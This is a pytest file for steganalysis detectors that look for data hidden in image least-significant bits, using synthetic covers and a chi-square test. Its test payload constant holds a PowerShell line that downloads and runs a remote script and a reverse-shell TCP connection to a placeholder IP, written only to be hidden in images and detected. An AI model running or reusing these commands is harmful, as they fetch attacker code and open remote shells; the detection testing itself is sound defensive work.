"""Tests for the sequential (prefix) LSB detectors in app/classical/sequential_lsb.py."""

import numpy as np
import pytest
from PIL import Image, PngImagePlugin
from scipy.ndimage import gaussian_filter

from app.classical.sequential_lsb import (
    analyze_prefix_lsb_text,
    analyze_sequential_chi_square,
    pov_prefix_curve,
    text_evidence,
)
from app.evaluation.detectors import (
    AVAILABLE_DETECTORS,
    PrefixLSBTextDetectorAdapter,
    SequentialChiSquareDetectorAdapter,
    get_detector,
)

SCRIPT = (
    b"iex (new-object net.webclient).downloadstring('http://198.51.100.7/a.ps1')\n"
    b"$client = New-Object System.Net.Sockets.TCPClient('198.51.100.7', 4444);\n"
)
ETH = b'"0xaa2498d85bA7559006f90110A4Bc33c10A06c1AF"\n'
ORDERS = {"RGB": (0, 1, 2), "BGR": (2, 1, 0)}


def textured_cover(h=128, w=128, seed=0):
    """Smooth, noisy RGB cover with values kept away from 0/255 (LSB plane close to random)."""
    rng = np.random.default_rng(seed)
    yy, xx = np.mgrid[0:h, 0:w]
    base = 128 + 50 * np.sin(xx / 9.0) * np.cos(yy / 13.0)
    chans = [base + gaussian_filter(rng.normal(0, 14, (h, w)), 1.0) + 10 * c for c in range(3)]
    return np.clip(np.stack(chans, axis=-1), 20, 235).astype(np.uint8)


def embed_sequential(cover, payload, order="BGR", header=True):
    """LSB replacement from pixel (0, 0): optional 64-bit big-endian length, then payload."""
    data = (len(payload).to_bytes(8, "big") if header else b"") + payload
    bits = np.unpackbits(np.frombuffer(data, dtype=np.uint8))
    flat = cover[:, :, ORDERS[order]].reshape(-1).copy()
    assert bits.size <= flat.size
    flat[: bits.size] = (flat[: bits.size] & 0xFE) | bits
    stego = np.empty_like(cover)
    stego[:, :, ORDERS[order]] = flat.reshape(cover.shape)
    return stego


# --- (b) prefix LSB text test ---------------------------------------------------------

def test_text_payload_detected_on_textured_cover():
    cover = textured_cover()
    clean = analyze_prefix_lsb_text(cover)
    res = analyze_prefix_lsb_text(embed_sequential(cover, SCRIPT))

    assert clean["flagged"] is False and clean["score"] < 0.5
    assert res["flagged"] is True and res["evidence"] > 20
    # The format is recovered, not assumed: BGR order, MSB-first, header skipped.
    assert res["best"]["stream"] == "BGR"
    assert res["best"]["bit_order"] == "msb_first"
    assert res["best"]["bit_offset"] == 0
    assert res["best"]["start_byte"] == 8


def test_channel_order_is_searched_not_assumed():
    res = analyze_prefix_lsb_text(embed_sequential(textured_cover(seed=1), SCRIPT, order="RGB"))
    assert res["flagged"] is True
    assert res["best"]["stream"] == "RGB"


def test_short_payload_on_flat_black_cover():
    """Mirrors the dataset: transparent-black top rows, ~45-byte ethereum-style payload."""
    cover = np.zeros((64, 512, 3), dtype=np.uint8)
    clean = analyze_prefix_lsb_text(cover)
    res = analyze_prefix_lsb_text(embed_sequential(cover, ETH))
    assert clean["evidence"] == 0.0 and clean["score"] == 0.0
    assert res["flagged"] is True


@pytest.mark.parametrize("pattern", [
    "flat_one_odd_channel",     # (even, odd, even) -> b"I$\x92" repeated if unguarded
    "two_pixel_dither",
    "single_channel_alternating",
])
def test_periodic_lsb_patterns_are_not_text(pattern):
    img = np.zeros((128, 128, 3), dtype=np.uint8)
    if pattern == "flat_one_odd_channel":
        img[...] = (200, 201, 200)
    elif pattern == "two_pixel_dither":
        img[...] = (200, 201, 200)
        img[:, 1::2] = (201, 200, 201)
    else:
        img[...] = 100
        img[:, 1::2, 0] = 101
    res = analyze_prefix_lsb_text(img)
    assert res["flagged"] is False, res["best"]


def test_sparse_printable_bytes_in_periodic_region_are_not_text():
    """Flat colour patches with parity changes: printable bytes only at pattern transitions."""
    img = np.zeros((128, 256, 3), dtype=np.uint8)
    img[...] = (200, 201, 200)
    rng = np.random.default_rng(4)
    for x in rng.choice(256, 40, replace=False):
        img[:, x:x + 3] = (201, 200, 200)
    assert analyze_prefix_lsb_text(img)["flagged"] is False


def test_row_repeated_texture_is_not_text():
    """Every row identical (e.g. a horizontal gradient): one row's bytes repeated must not add up."""
    row = textured_cover(1, 256, seed=5)
    img = np.repeat(row, 256, axis=0)
    assert analyze_prefix_lsb_text(img)["flagged"] is False


def test_text_evidence_needs_text_density_not_just_volume():
    # A moderately elevated text fraction (0.46, seen in structured natural LSB planes)
    # gives no evidence however long the window; dense text does after a few dozen bytes.
    assert text_evidence(np.array([4600]), np.array([10000]))[0] == 0.0
    assert text_evidence(np.array([29]), np.array([30]))[0] > 5.0
    assert text_evidence(np.array([0]), np.array([0]))[0] == 0.0


def test_random_binary_payload_on_textured_cover_is_not_detected():
    """Documented limitation: compressed/encrypted payloads in textured covers look like noise."""
    payload = np.random.default_rng(7).integers(0, 256, 2000, dtype=np.uint8).tobytes()
    res = analyze_prefix_lsb_text(embed_sequential(textured_cover(seed=2), payload))
    assert res["flagged"] is False


def test_prefix_text_handles_grayscale_and_tiny_images():
    gray = textured_cover()[:, :, 0]
    res = analyze_prefix_lsb_text(gray)
    assert res["best"]["stream"] == "L"
    assert 0.0 <= res["score"] <= 1.0

    tiny = analyze_prefix_lsb_text(np.zeros((2, 2, 3), dtype=np.uint8))
    assert tiny["score"] == 0.0 and tiny["flagged"] is False


def test_prefix_text_rejects_bad_input():
    with pytest.raises(ValueError):
        analyze_prefix_lsb_text(np.zeros((8, 8, 3), dtype=np.float32))
    with pytest.raises(ValueError):
        analyze_prefix_lsb_text(np.zeros((8, 8, 4), dtype=np.uint8))
    with pytest.raises(TypeError):
        analyze_prefix_lsb_text(123)


# --- (a) Westfeld sequential pair-of-values chi-square ---------------------------------

def even_cover(h=128, w=128):
    """All-even cover: every pair (2k, 2k+1) is maximally unequal, so p ~ 0 when clean."""
    return (textured_cover(h, w) // 2 * 2).astype(np.uint8)


def test_pov_curve_matches_hand_computation():
    samples = np.array([0] * 30 + [1] * 10 + [4] * 6 + [5] * 6 + [9] * 3, dtype=np.uint8)
    p, stat, df = pov_prefix_curve(samples, [len(samples)], min_pair_count=5)
    # Pairs used: (0,1): (30-10)^2/40 = 10, (4,5): 0; pair (8,9) has 3 < 5 samples.
    assert df[0] == 2
    assert stat[0] == pytest.approx(10.0)
    assert p[0] == pytest.approx(np.exp(-5.0))  # chi2.sf(10, 2) = exp(-10/2)


def test_sequential_chi_square_finds_uniform_payload_prefix():
    cover = even_cover()
    n = cover.size
    clean = analyze_sequential_chi_square(cover)
    assert clean["streams"]["interleaved"]["largest_consistent_prefix"] == 0

    rng = np.random.default_rng(3)
    embedded = n // 4
    flat = cover.reshape(-1).copy()
    flat[:embedded] = (flat[:embedded] & 0xFE) | rng.integers(0, 2, embedded, dtype=np.uint8)
    res = analyze_sequential_chi_square(flat.reshape(cover.shape))

    largest = res["streams"]["interleaved"]["largest_consistent_prefix"]
    assert embedded * 0.5 <= largest <= embedded
    assert res["score"] > clean["score"]
    assert 0.0 < res["estimated_payload"] <= 0.25 + 1e-9


def test_sequential_chi_square_underestimates_plaintext_payload():
    """Documented limitation: ASCII bits are biased (bit 7 = 0), so p drops inside the payload."""
    cover = even_cover()
    text = (SCRIPT * 40)[:3000]
    stego = embed_sequential(cover, text, header=False)
    res = analyze_sequential_chi_square(stego)
    assert res["streams"]["interleaved"]["largest_consistent_prefix"] < 0.5 * len(text) * 8


# --- Adapters --------------------------------------------------------------------------

def test_new_detectors_are_registered():
    assert AVAILABLE_DETECTORS["sequential_chi_square"] is SequentialChiSquareDetectorAdapter
    assert AVAILABLE_DETECTORS["prefix_lsb_text"] is PrefixLSBTextDetectorAdapter
    assert get_detector("prefix_lsb_text").name == "prefix_lsb_text"
    assert get_detector("sequential_chi_square").name == "sequential_chi_square"


@pytest.mark.parametrize("name", ["prefix_lsb_text", "sequential_chi_square"])
def test_adapters_ignore_file_level_properties(tmp_path, name):
    """Same RGB pixels saved as plain RGB and as RGBA + metadata must score identically."""
    pixels = embed_sequential(np.zeros((64, 256, 3), dtype=np.uint8), ETH)
    rgb_path = tmp_path / "plain.png"
    Image.fromarray(pixels, "RGB").save(rgb_path)

    rgba = np.dstack([pixels, np.zeros(pixels.shape[:2], dtype=np.uint8)])
    info = PngImagePlugin.PngInfo()
    info.add_text("Software", "test")
    rgba_path = tmp_path / "with_alpha.png"
    Image.fromarray(rgba, "RGBA").save(rgba_path, pnginfo=info, dpi=(72, 72))

    adapter = get_detector(name)
    a, b = adapter.predict(rgb_path), adapter.predict(rgba_path)
    assert a["score"] == b["score"]
    assert a["prediction"] == b["prediction"]
    assert 0.0 <= a["score"] <= 1.0
    assert set(a) >= {"score", "prediction", "estimated_payload", "latency_ms", "raw"}


def test_sequential_chi_square_adapter_drops_prefix_curves(tmp_path):
    path = tmp_path / "cover.png"
    Image.fromarray(textured_cover(), "RGB").save(path)
    raw = get_detector("sequential_chi_square").predict(path)["raw"]
    assert "p_values" not in raw["streams"]["interleaved"]
    assert "largest_consistent_prefix" in raw["streams"]["interleaved"]
